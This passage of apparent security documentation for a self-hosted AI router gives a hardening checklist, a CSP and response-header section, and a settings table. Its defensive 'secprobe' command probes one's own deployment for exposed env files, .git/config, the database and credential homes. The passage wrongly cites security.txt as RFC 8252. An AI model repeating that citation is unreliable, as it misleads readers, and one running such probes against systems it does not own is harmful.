2. Set `BUNCHA_AI_ALLOW_PRIVATE_ENGINE_URLS=false`, **and** close public signup
   (`BUNCHA_AI_ALLOW_PUBLIC_SIGNUP=false`) or keep `BUNCHA_AI_SIGNUP_AUTO_APPROVE` off (#451). Either
   half is the control on its own — an account that cannot exist cannot register a server — and the
   Settings page's **Account signup** card warns while both are open.
3. Set `BUNCHA_AI_COOKIE_SECURE=true` and serve only over TLS — **and add
   `Strict-Transport-Security` at that TLS endpoint** (#444): the router does not send it, and the only
   thing here that does is the Caddyfile in [`self-host-https.md`](self-host-https.md). Without it a first
   visit or a typed `http://` still lands in the clear with the session cookie in it. `secprobe` reports
   whether it is there.
4. Seed the bootstrap admin (no generated console password) and require strong passwords.
5. Set a non-zero `BUNCHA_AI_RATE_LIMIT_PER_KEY_PER_MIN`.
6. Keep the realtime socket caps on (`BUNCHA_AI_REALTIME_MAX_SESSIONS_PER_KEY`, shipped at 8,
   and `BUNCHA_AI_REALTIME_MAX_SESSIONS_PER_IP` where one address means many keys, #270). A
   realtime session is not a request: the buckets above charge one token per handshake and never
   bound how many sockets stay open, and an idle socket asks for nothing while the router carries it.
7. Leave the failed-sign-in guard on (`BUNCHA_AI_LOGIN_FAIL_THRESHOLD`, `_WINDOW_S`,
   `_BACKOFF_MAX_S`, `_IP_LIMIT_PER_MIN`, #244) and read the Users page's **Failed sign-ins** panel
   after any restart or deploy — it is where a run against the panel shows up.
8. Configure `ip_allowlist` to restrict `/v1` to known client ranges, and when a reverse proxy fronts
   the router name that proxy in `trusted_proxy_cidrs` so the address-based controls read the caller
   instead of the proxy (#443). Naming a peer is the lax direction — it decides whose forwarded chain
   this router believes — so doing it through a config document needs the acknowledgement in item 12.
9. Run the router as the non-root container user (uid/gid `10001`) with a dedicated data volume.
10. Probe the live deployment for a served env file with the load tool's security mode —
   `uv run python -m scripts.loadtest secprobe --base-url "$BASE" --json-out secprobe.jsonl` — which
   runs the whole battery (env files, `.git/config`, `data/buncha_ai.db`, credential homes, `/static`
   traversal), every public and admin surface unauthenticated, and the error envelopes, then writes a
   written result and exits non-zero on any finding (#195). It also checks the browser-facing hardening
   headers on every response it sees (#281, §13) — the half only a live run can see, because a proxy
   answering a path itself decides its own headers — and it allows a 200 on one path only, the disclosure
   file, and only when the body really is a security.txt. A proxy or static handler in front of the
   router is the thing that can break either, and the app's own test suite cannot see it.
11. If the MCP server runs over HTTP rather than stdio, give it its own inbound credential
    (`BUNCHA_AI_MCP_AUTH_TOKEN`, #272) and a `BUNCHA_AI_MCP_ALLOWED_HOSTS` list for any wildcard
    bind. Without the first the process refuses to start, which is the point: its tools mint tunnel
    tokens.
12. Do not let a config document decide this box's posture (#279). `GET /config` exports
    `cookie_secure`, `allow_private_engine_urls` and `trusted_proxy_cidrs` with the rest of the
    runtime settings, so replaying someone's export onto a hardened instance would take its
    protections off in a call that answers 200. A row that moves one of those three the **lax** way is
    refused — skipped, counted as `posture_skipped`, logged as `config_posture_skipped` naming both
    values — while the rest of the document applies. Acknowledge it on the call
    (`?acknowledge_posture=true`) when you mean the loosening, and the move lands with its old and new
    values reported in the response, the log and a `config_posture_changed` notification. Tightening
    needs no acknowledgement, so pushing a hardened baseline out to a fleet is the ordinary case.
    `PUT /admin/api/v1/settings` and the Settings page accept either direction — there the operator is
    deciding about the router in front of them — and the page groups the three keys on a **Security
    posture** card that tags any one currently running unprotected.
13. Publish a disclosure contact (`BUNCHA_AI_SECURITY_CONTACT`, #281). Blank is the default and it
    publishes nothing: `/.well-known/security.txt` answers 404 exactly like an unknown path. A
    `mailto:` address is the safer value — an `https://` disclosure URL advertises an endpoint on your
    infrastructure that any stranger can reach without signing in, and `http://` is refused outright
    because a report over plain HTTP carries the proof of an unpatched flaw unencrypted (§10).
14. Decide what an erasure keeps (§2's deletion vault, #293). Leaving `BUNCHA_AI_PII_SECRET` unset is a
    real answer — an erasure then removes the identity outright and nothing can be reconstructed after
    it — but then an abuse report about an account that has gone is unanswerable. If you set it, keep
    `deleted_account_pii_retention_days` at its default 30 rather than at the 90-day ceiling, and use
    `POST /admin/api/v1/users/{id}/pii-vault/hold` for the one subject an open incident is about instead
    of raising the window for everybody. Reads of the identity are logged with the acting admin and a
    stated reason, so `GET …/pii-vault`'s `read_count` is how you notice somebody looking.
15. Harden the release path before the repository is readable by strangers (#418). The images are built by
    a workflow that starts only from a tag, holds `packages: write`, and uses **no repository secret at
    all** — the push authenticates with the run's own token. So the control that decides whether a
    published image is trustworthy is *who may create a tag*, and GitHub's defaults (allow all actions,
    unpinned third-party actions, no tag or branch protection) do not constrain that. The repository-side
    supply-chain half is in place as of #1039: every `uses:` line in both workflows is pinned to a
    full-length commit SHA, `images.yml` publishes provenance attestations (`provenance: true`), and the
    workspace build backend (`hatchling`) is pinned in `uv.lock` as a build constraint. Still to do before
    going public: a tag-protection rule for `v*`, no direct pushes to `main`, an Actions allowlist narrowed
    to `actions/*` and `docker/*` with Dependabot keeping the SHA pins live, secret scanning with push
    protection for contributors, and a deliberate decision about package visibility — **a public repository
    does not publish its images**, and images staying private is precisely why an inference host cannot pull
    the agent without a **classic** `read:packages` token (fine-grained tokens cannot authorise a GHCR
    pull). #418's "Actions settings recorded" comment lists each item with what it closes. Base-image
    digests remain unpinned until a digest refresh job is decided (#1039).
16. Know what each image family proves (#933, #943). `:dev` is unverified bleeding edge: `dev` takes direct
    pushes with no PR or checks gate, and publishes the `dev`, `dev-<sha>` and `dev-<stamp>Z` tags for the
    fast test loop. `:latest` and the `v*` release tags are checks-passed by branch invariant: `main`
    requires a pull request and the `checks / gates` status check with admin bypass off, publishes `latest`
    (+ `latest-<sha>` / `latest-<stamp>Z`) on a push, and only `main` cuts `v*` release tags (a recorded
    convention, since branch protection does not cover tags). Before a new `main` build is pushed, the
    previous `latest` is retagged `:prevstable`, so `:prevstable` names the previous gated `main` build, not
    a build from an ungated branch. `devnext` is retired as the integration branch.

---

## 13. Browser-facing response hardening (#281)

Everything above is about what the router **accepts**. This section is about what it **says** on the way
out — the half a template change can break without any route, credential or setting being involved.

Before #281 the router put nothing of the sort on any response. Measured across 15 read-only GETs on a
running instance — pages, JSON, a static asset, the docs pages, two unauthenticated refusals — the
complete header set on `/` was `date`, `server`, `content-length`, `content-type`, `set-cookie`: five
lines about a page that controls the fleet. #105's review found no XSS sink (autoescape is on, the one
`| safe` is fed only numbers), so this is defence-in-depth for a change that has not happened yet, which
is exactly when such a control has to exist: the page that would need it is a cookie-authenticated admin
page, and #276 shows a stolen `lr_session` already survives a password change.

* **One list, one place.** `buncha_ai/security_headers.py` owns the header set and the policy, and the
  load tool's `secprobe` imports that same list (#195's rule), so a header the app must send is the
  header a live run demands. It is added by a pure-ASGI middleware mounted outermost — pages, `/v1`, the
  admin REST API, `/static`, the docs pages, the health endpoints and the error envelope are all
  covered, and streaming, SSE and realtime responses are not re-framed on the way out, for the same
  reason as `monitor/slow_log.py` (#221). An existing header is never overwritten: `/v1` relays only
  `content-type` and `retry-after` from an engine (#267), so nothing collides today, and the rule stops a
  future relay decision from silently replacing a control this module owns.
* **What each header is worth here.** `X-Content-Type-Options: nosniff` — the one header that protects
  against content the router did not author, since an engine's answer is relayed byte-for-byte and this
  router's origin is then speaking for it. `Referrer-Policy: same-origin` — admin paths carry ids and
  operator-authored server and model names, so a link out of an admin page would otherwise hand the
  fleet's internal names to whoever owns the target. `X-Frame-Options: DENY` plus CSP
  `frame-ancestors 'none'` — a second control behind `SameSite=Lax`, and the one needed the moment anyone
  sets `SameSite=None`. `Cache-Control: no-store` on everything that describes the deployment or a
  request — the dashboard carries the request log — and deliberately not under `/static`, where the
  assets are cacheable and describe nothing. #482 then states how long the cacheable ones may be kept: the
  vendored font faces (`/static/fonts`, a megabyte of bytes) leave with `max-age=31536000, immutable`, and
  the stylesheet and scripts leave with no caching instruction at all, so they revalidate and an upgrade
  cannot strand a panel on old styles. `buncha_ai/static_assets.py` owns that split.
* **`server: uvicorn` is removed at the server**, not the app: `serve()` passes `server_header=False`. It
  is only a version banner, but it is the one header that names which software and release to go hunting
  for. The access log is not turned off as a side effect (#269's operational log is the reason that
  matters). Your front proxy adds its own `Server` header — see `docs/deployment.md` §3 if you want the
  deployment unadvertised end to end.
* **The policy.** `default-src 'self'`, `script-src 'self'`, `style-src 'self' 'unsafe-inline'`,
  `img-src 'self'`, `connect-src 'self'`, `frame-ancestors 'none'`, `base-uri 'none'`,
  `object-src 'none'`, `form-action 'self'`. No `report-uri`, because there is no collector here and a
  policy that reports to a made-up URL is noise; put a collector in front if you want one, and remember
  that two policies are enforced as their intersection. `'unsafe-inline'` appears in `style-src` only and
  is stated rather than apologised for: four templates put a `style="…"` on an element — analytics' bars,
  Settings' hidden reset form — and CSS cannot execute the way script does. `img-src 'self'` is enough
  because the router serves no third-party image and no `data:` URI; the graphs are inline SVG inside the
  document, which is not a fetch. `connect-src 'self'` is enough because the admin UI's three fetches
  (dashboard tiles, the sharing picker's search, the roll-name dice) are its own endpoints.
* **Why the strict `script-src` is affordable.** #281's first step moved every inline `<script>` block and
  every inline event handler out of the templates into `/static`, with the per-row facts left in the
  markup as attributes — `data-confirm="Delete server X? Its metrics and history are kept."`,
  `data-reset-setting="pin_ttl_s"` — and one delegated handler in `ui.js` answering them. A destructive
  confirmation that stops firing looks exactly like a confirmation that was never asked for, so the move
  was tested as a move: `tests/test_no_inline_script.py` pins that no page serves inline JavaScript and
  that each behaviour still lives in a file the page that needs it loads. With that true,
  `script-src 'self'` turns #105's "there is no XSS sink today" into "a template change cannot invent
  one": script written into a response body, or fetched from a host the operator never published, does
  not run.
* **The two docs pages are exempted, not vendored.** `/docs`, `/docs/oauth2-redirect` and `/redoc` load
  Swagger UI and ReDoc from `cdn.jsdelivr.net`, and Swagger's page needs `'unsafe-inline'` because FastAPI
  writes the `SwaggerUIBundle({…})` initialiser inline. The router does not author those pages, and
  `/openapi.json` is public by design (`docs/admin-api.md`), so the exemption is three exact paths — not
  a `/docs` prefix, because the admin surface's `/{path:path}` catch-all means a path merely *named*
  nearby is one the router answers. Vendoring the bundles would mean shipping a copy of somebody else's
  JavaScript and keeping it current, which is a larger supply chain than the header exists to close.
  ReDoc is registered by the app with `with_google_fonts=False`, which is what narrows its exemption to
  one CDN and no inline script. Everything else about those pages still applies: `nosniff`,
  `X-Frame-Options`, `no-store`, `frame-ancestors 'none'`, `base-uri 'none'`.
* **`/.well-known/security.txt`** (RFC 8252) is published only when `security_contact` is set, and blank
  is the default — the path answers 404 exactly like an unknown path, so a deployment with no stated
  contact says that instead of inventing a contact nobody reads. The one accepted pair of lines is
  `Contact:` and `Expires:`, with `Expires:` recomputed a year out on every response so the file cannot go
  quietly stale; retiring a contact is blanking the setting. `mailto:` or `https://` only, validated on
  the write (the boot, the Settings page, `PUT /settings`) rather than at the render, and `http://`
  refused for the reason in §10. The Settings page's **Vulnerability disclosure** card carries the
  mailto-vs-public-form tradeoff, because that decision belongs to the operator. #371 moved that card to
  the bottom of the page, above the Advanced tier: it is a set-and-forget field, and the page's own rule
  is that rarely-touched things go below the ones an operator tunes.
* **The deployment half.** `secprobe --base-url …` (#195, checklist item 10) demands this list from a
  live instance, because a proxy that answers a path itself decides its own headers. The four headers are
  checked for their **values** — a proxy rewriting one has weakened the control while leaving it present —
  and the policy for **presence only**: two policies intersect, so a front end adding a stricter one has
  hardened the response and must not be reported as a finding. A probe cannot tell a *replaced* policy
  from an *added* one, so if your front end rewrites `Content-Security-Policy`, pin the value yourself;
  `tests/test_security_headers.py` is the reference for what the app sends. `docs/deployment.md` §3 is the
  proxy-side runbook.

---

## 14. Security settings at a glance

**A public box gets a startup warning when its posture is lax (#1034).** Defaults stay as they are
so LAN and dev installs do not warn; when `public_url` names a non-private host, one `WARNING`
(`public_posture_lax`) at startup — and a line on the Settings page's Security posture card — names
the lax combinations: `cookie_secure` off while `public_url` is `https://`, an unset
`engine_secret`, an unset/ephemeral `session_secret`, and `allow_public_signup` on with
`signup_auto_approve` on (new accounts created with no approval step). A **gated** signup — open,
but auto-approve off, so every new account waits for an admin on the Users page — is not lax: it
gets one calm informational line on the posture card and never the WARNING (#1123). The startup
line is the primary surface so an agent configuring the instance sees it in logs,
and it is logged **after** the persisted Settings rows are applied: a public address set on the Settings
page warns at the next start as surely as one set in the environment, rather than starting silent while
that same card warned (#1034's amendment).

Everything above is organised by threat. This table is organised by knob: the settings whose value changes
what this router **accepts from a client**, **agrees to dial**, **records**, or **reveals**, each with the
default it ships with and the section that carries its rule. It is what to read before hardening a box, and
it is deliberately a pointer rather than a second copy of each rule — the sentences below say what a value
decides, not how the mechanism works.

`tests/test_docs_currency.py` checks every key here against `config.Settings` and its stated default against
the catalog's, and checks that the keys this reference promises to cover are present. A security-relevant
setting therefore cannot be added to the code and quietly missed here, or left here after it is renamed.

| Setting | Default | Editable | What the value decides | Rule |
|---|---|---|---|---|
| `session_secret` | `unset` | boot | Signs the session, CSRF and flash cookies. Unset, a fresh one is generated each boot, so every restart signs out every browser; two boots under one secret share their sessions. | §2 |
| `engine_secret` | `unset` | boot | Encrypts every server's engine API key. Unset, keys are encrypted under `session_secret` — the pre-#247 coupling, so rotating either one stops every engine call. | §2 |
| `engine_secret_previous` | `[]` | boot | Keys still accepted for decryption while a rotation drains the stored rows. Drop one only once the Settings page's unreadable count says nothing needs it. | §2 |
| `secret_key` | `unset` | boot | The old name of `session_secret`, read only for compatibility with a pre-#247 environment, and reported when it is what signed a row. | §2 |
| `pii_secret` | `unset` | boot | Encrypts the deletion vault. Unset is a real answer: an erasure anonymises immediately and nothing can be reconstructed after it. | §2 |
| `bootstrap_admin_password` | `unset` | boot | The first admin account's password. Unset, one is generated at first boot and printed once to the console — never into the structured logs. Seed it instead for a headless deploy. | §3 |
| `bootstrap_print_password` | `true` | boot | Whether that generated password is printed. Suppressing it leaves the account seeded but its password known only to whoever can reset it. | §3 |
| `cookie_secure` | `false` | live | Whether session/CSRF cookies carry the `Secure` flag. `true` is correct for a TLS-served panel — and the router sends no HSTS itself (#444). | §10 |
| `trusted_proxy_cidrs` | `[]` | live | Which front proxies may name the client address: a connection from one of them has `X-Forwarded-For` read from the right, and any other connection keeps its unforgeable TCP peer (#443). Empty believes no forwarded header at all, which is the hardened value; adding an entry is the lax direction, so a config document may not do it unacknowledged (#279). | §4, §7 |
| `allow_private_engine_urls` | `true` | live | Whether a direct-mode engine URL may aim at a private or loopback address. Turning it off is a **revocation**: stored servers that aim there leave routing at once and cannot be re-enabled by hand while it is off. On by purpose, and what keeps that safe is registration below (#451). | §6 |
| `ip_allowlist` | `[]` | live | Which source addresses may call `/v1` at all. Empty means every address, which is the ordinary deployment and not a hardening choice. | §8 |
| `allow_public_signup` | `true` | live | Whether anyone may create an account. Off leaves accounts to an administrator. Beside `allow_private_engine_urls` on, it is also what lets a stranger ask the router what answers inside the private network, and the Settings page says so on the card while both are open (#451). | §4, §6 |
| `signup_auto_approve` | `false` | live | Whether a new account may sign in immediately or waits for approval. Off is the approval the private-address default leans on (#451), so turning it on removes the last human check on who may register a server. | §4, §6 |
| `signup_ip_limit_per_min` | `6` | live | Sign-up submissions per minute from one address — the only identity a signup has, and the reason it is not enough on its own. `0` turns it off. | §4 |
| `signup_global_limit_per_min` | `30` | live | Sign-up submissions per minute across the whole router, from every address together. The half a run cannot widen by changing source address, and therefore the bound on how often the form can be asked which names exist. `0` turns it off. | §4 |
| `signup_backoff_max_s` | `60` | live | The longest wait an over-budget sign-up submission is told to wait for, once per attempt and doubling. `0` keeps the refusals and stops them growing. | §4 |
| `login_fail_threshold` | `3` | live | Failed sign-ins against one username, inside the window below, that start slowing further attempts. A correct sign-in clears the count. | §4 |
| `login_fail_window_s` | `900` | live | How far back failed sign-ins are counted, so a penalty ages out instead of becoming a lockout. | §4 |
| `login_backoff_max_s` | `60` | live | The longest one sign-in attempt is held. `0` turns the delay off; the address cap below still applies. | §4 |
| `login_ip_limit_per_min` | `60` | live | Sign-in attempts per minute from one address, charged before the password is checked. `0` turns it off. | §4 |
| `key_identify_limit_per_min` | `10` | live | Key lookups per minute from one signed-in account, on either door of the paste-a-key identify form — charged before the lookup, refunded when the value matches one of the account's own keys, so only misses cost. `0` turns it off. | §2 |
| `password_verify_limit_per_min` | `5` | live | Password confirmations per minute from one signed-in account, across the three doors that ask for the current password again: change it, erase the account on the Profile page, and that erase over REST. Charged before the password comparison, refunded when it matches, so only failures cost — and a refused attempt never compares. `0` turns it off. |
| `allow_anonymous_access` | `false` | live | Whether `/v1` answers at all without a client key. Refused while the keyless address cap below is `0`, in both directions. | §7 |
| `anonymous_max_request_body_bytes` | `1048576` | live | The body ceiling for a keyless request, enforced before routing; only ever tighter than the general request cap. | §7 |
| `rate_limit_per_key_per_min` | `0` | live | Requests per minute per client key. `0` means uncapped, which is the shipped default — a key is a bearer token, so this is the cap that bounds what one leaked key can spend. | §7 |
| `rate_limit_per_ip_unauth_per_min` | `60` | live | Requests per minute from one address when it arrives without a usable credential. On by default, and the reason anonymous access may be turned on at all. | §7 |
| `rate_limit_per_ip_per_min` | `0` | live | Requests per minute from one address **after** a key has authenticated. Off by default, because one address is often a whole office behind one exit; checked after the per-key cap, so a rejection still names the key's limit. | §7 |
| `realtime_max_sessions_per_key` | `8` | live | Concurrent realtime sockets per key. A session is not a request, so the buckets above charge the handshake and never bound the open socket. | §7 |
| `realtime_max_sessions_per_ip` | `0` | live | Concurrent realtime sockets per address. `0` is off; set it where one address means many keys. | §7 |
| `realtime_max_queued_events` | `32` | live | How many events one realtime session may bank while its turn is still running. Turns run one at a time, so each frame waiting is a later engine request that takes a queue slot and is billed to that key; a flooded session is answered with an `error` event and its excess frame dropped. | §7 |
| `max_request_body_bytes` | `67108864` | live | The largest request body the router reads (64 MiB), refused as 413 before routing rather than buffered. | §11 |
| `max_response_body_bytes` | `67108864` | boot | The largest upstream answer the router holds in memory (64 MiB). Over it is a `502 response_too_large`, never a truncated answer, and it also bounds a tunneled answer nobody is reading. | §11 |
| `cors_allow_origins` | `[]` | boot | Origins a browser may call the router from. Empty mounts no CORS middleware at all, which is right for a router no browser calls directly. | `docs/api.md` §9 |
| `request_log_retention_days` | `30` | live | How long request rows are kept. A row carries ids, counts, statuses and timings and no prompt or answer text (`docs/routing.md` §10), so this is a debugging window rather than a record of what was said. The day being pruned is folded into per-machine, per-model totals first (#716), and those totals name no account, so the window bounds individual attempts and not the fleet's history. | `docs/settings.md` |
| `deleted_account_pii_retention_days` | `30` | live | How long an erased account's encrypted identity stays in the vault. Code bounds it at 90; a hold on one subject beats raising the window for everybody. | §2 |
| `security_contact` | `unset` | live | Whether `/.well-known/security.txt` is published. Blank answers 404 like an unknown path; `http://` is refused on the write. | §13 |

Three ways this table is not the whole story:

* **A stored credential is not a setting.** A client key, a tunnel token and a server's engine API key are
  rows, not fields, and they are the reason §2's rotation rules exist. `notify_gotify_token` is the one
  runtime field that holds a secret rather than a preference, and §2 says what happens to it.
* **Two knobs are not settings at all.** `Strict-Transport-Security` (#444) and the response-hardening
  headers (§13) are sent by whatever terminates TLS, so no field here can set them; `secprobe` (#195) is
  how you find out whether your front end did.
* **The MCP server's own credential is environment-only.** `BUNCHA_AI_MCP_AUTH_TOKEN` and
  `BUNCHA_AI_MCP_ALLOWED_HOSTS` (#272) belong to a separate process and refuse it from starting without
  them; they are in `docs/mcp.md`, not here.
